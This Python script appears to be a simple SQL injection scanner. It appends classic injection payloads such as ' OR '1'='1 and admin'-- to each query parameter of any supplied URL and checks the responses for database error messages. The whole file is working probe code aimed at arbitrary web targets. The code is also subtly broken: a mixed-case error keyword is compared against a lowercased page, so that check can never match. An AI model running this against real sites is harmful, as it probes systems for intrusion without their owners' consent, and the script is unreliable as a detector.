import requests
from urllib.parse import urlparse, parse_qsl, urlencode, urlunparse

# common SQLi payloads to inject into parameters (non-destructive)
PAYLOADS = [
    "' OR '1'='1",
    "' OR 1=1--",
    "\" OR \"1\"=\"1",
    "1' OR '1'='1",
    "admin'--",
    "' OR sleep(0) --",  # sleep(0) benign
]

# common SQL error keywords to look for in responses
SQL_ERRORS = [
    "you have an error in your sql syntax",
    "mysql_fetch",
    "syntax error",
    "unclosed quotation mark",
    "sqlite3.OperationalError",
    "psql: error",
    "native client",
]

def test_sqli(url, timeout=8):
    parsed = urlparse(url)
    qs = dict(parse_qsl(parsed.query))
    results = {}

    if not qs:
        return {"note": "no_query_parameters"}

    for param in list(qs.keys()):
        orig = qs[param]
        results[param] = []
        for payload in PAYLOADS:
            qs[param] = orig + payload
            new_q = urlencode(qs)
            new_url = urlunparse(parsed._replace(query=new_q))
            try:
                r = requests.get(new_url, timeout=timeout, allow_redirects=True)
                body = (r.text or "").lower()
                found_errors = [e for e in SQL_ERRORS if e in body]
                results[param].append({
                    "payload": payload,
                    "url": new_url,
                    "status": r.status_code,
                    "length": len(body),
                    "sql_error_found": bool(found_errors),
                    "errors": found_errors
                })
            except Exception as e:
                results[param].append({"payload": payload, "url": new_url, "error": str(e)})
        qs[param] = orig
    return results
